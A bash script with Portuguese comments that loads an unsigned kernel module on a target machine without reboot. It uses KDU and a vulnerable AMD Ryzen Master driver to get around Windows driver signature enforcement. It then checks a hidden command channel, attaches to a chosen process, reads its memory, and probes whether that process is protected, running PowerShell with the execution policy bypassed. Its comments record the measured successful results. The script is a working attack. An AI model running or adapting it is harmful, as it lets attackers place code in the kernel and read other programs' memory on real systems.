#!/usr/bin/env bash
# kdu_lab_up.sh — sobe o modulo de bancada no cliente REAL sem reboot (caminho D0, medido em 2026-11-21).
#
# Medido nesta rodada (Windows 10.0.19045 x64, SecureBoot on, DSE enforced):
#   caminho SCM:  sc start HvLabA  -> FAILED 577 (Windows cannot verify the digital signature for this file)
#   caminho BYOVD: kdu -prv 30 -map <sys> -> "Shellcode result: NTSTATUS (0x0)" / "Return value: 1"
#   canal:         open \\.\NUL -> OK ; ping exige flags & 0x80000000 (MO_PING_FLAG_CHANNEL_MARKER)
#
# Uso: bash kdu_lab_up.sh            (usa os caminhos default medidos)
#      SYS=C:/caminho/x.sys bash kdu_lab_up.sh
set -u

KDU_BIN=${KDU_BIN:-C:/hvstack_v2/kdu/bin/kdu.exe}
SYS=${SYS:-C:/hv/HvCoreLab.sys}
CLI=${CLI:-C:/hv/work-65e/src/build/out/mo_cli.exe}
PIDCLIENT=${PIDCLIENT:-20060}
LOG=${LOG:-C:/hv/kdu_map.log}
PRV=${PRV:-30}   # provider #30 = AMD Ryzen Master Service Driver (medido com: kdu.exe -list)

[ -f "$KDU_BIN" ] || { echo "FALHA: kdu nao encontrado em $KDU_BIN"; exit 1; }
[ -f "$SYS" ]     || { echo "FALHA: sys nao encontrado em $SYS (caminho ERRADO = 'Input file cannot be found')"; exit 1; }

echo "== 1) sha256 do modulo que vai ser mapeado"
sha256sum "$SYS"

echo "== 2) map via KDU (provider $PRV), sem reboot"
cd "$(dirname "$KDU_BIN")" || exit 1
"./$(basename "$KDU_BIN")" -prv "$PRV" -map "$SYS" > "$LOG" 2>&1
echo "kdu exit=$? (1 = sucesso na convencao do KDU)"
grep -aE "Provider:|Shellcode result|Return value|Input file|rror" "$LOG" | tail -6

echo "== 3) canal: ping no nome abrivel (\\\\.\\NUL) — exige marcador 0x80000000"
OUT=$("$CLI" ping 2>&1)
echo "$OUT"
case "$OUT" in
  *flags=2147483648*) echo "CANAL-OK (marcador presente)" ;;
  *) echo "CANAL-FALHOU"; exit 1 ;;
esac

echo "== 4) prova de leitura ida-e-volta no cliente (8 B no base do PE)"
"$CLI" attach "$PIDCLIENT" 2>&1 | head -1
"$CLI" read "$PIDCLIENT" 0x7FF62C4B0000 8 2>&1 | head -2

echo "== 5) protecao do alvo (PPL) — medido: Type=0 (nao PPL)"
powershell -NoProfile -ExecutionPolicy Bypass -File "$(dirname "$0")/HvLabProbe.ps1" "$PIDCLIENT" 2>&1 | grep -E "protection"
